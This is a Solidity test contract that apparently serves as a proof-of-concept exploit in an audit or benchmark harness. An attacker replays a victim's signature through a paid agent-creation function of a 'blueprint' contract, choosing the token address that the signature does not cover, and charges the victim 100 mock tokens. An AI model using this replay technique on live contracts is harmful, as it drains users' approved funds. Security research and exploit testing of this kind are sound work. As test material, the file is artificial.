// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_232_L05b2_r3 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _victimSign(bytes32 pid, string memory prop, string memory url)
        private
        view
        returns (bytes memory sig, address victim)
    {
        uint256 pk = 0xA11CE;
        victim = vm.addr(pk);
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setupPayment();

        address attacker = vm.addr(0xBEEF);
        _attacker(attacker);

        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory prop = "ipfs://victim-proposal";
        string memory url = "https://app.crestal.network";

        (bytes memory sig, address victim) = _victimSign(pid, prop, url);
        _victim(victim);

        // victim holds tokens and approved the protocol (normal setup for paid agent creation)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // attacker replays victim's signature through the PAID agent-creation path,
        // choosing tokenAddress themselves (not covered by the signed digest)
        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithTokenWithSig(
            pid, prop, workerAddress, url, address(mockToken), sig
        );

        uint256 loss = victimBefore - mockToken.balanceOf(victim);
        assertEq(loss, 100e18, "victim not charged");
        assertTrue(reqId != 0, "agent not created");

        (, , bytes32[] memory deps) = blueprint.getProjectInfo(pid);
        assertEq(deps.length, 1, "deployment not registered");

        _impact("victim_loss", loss);
        _impact("amount", 100e18);
    }
}
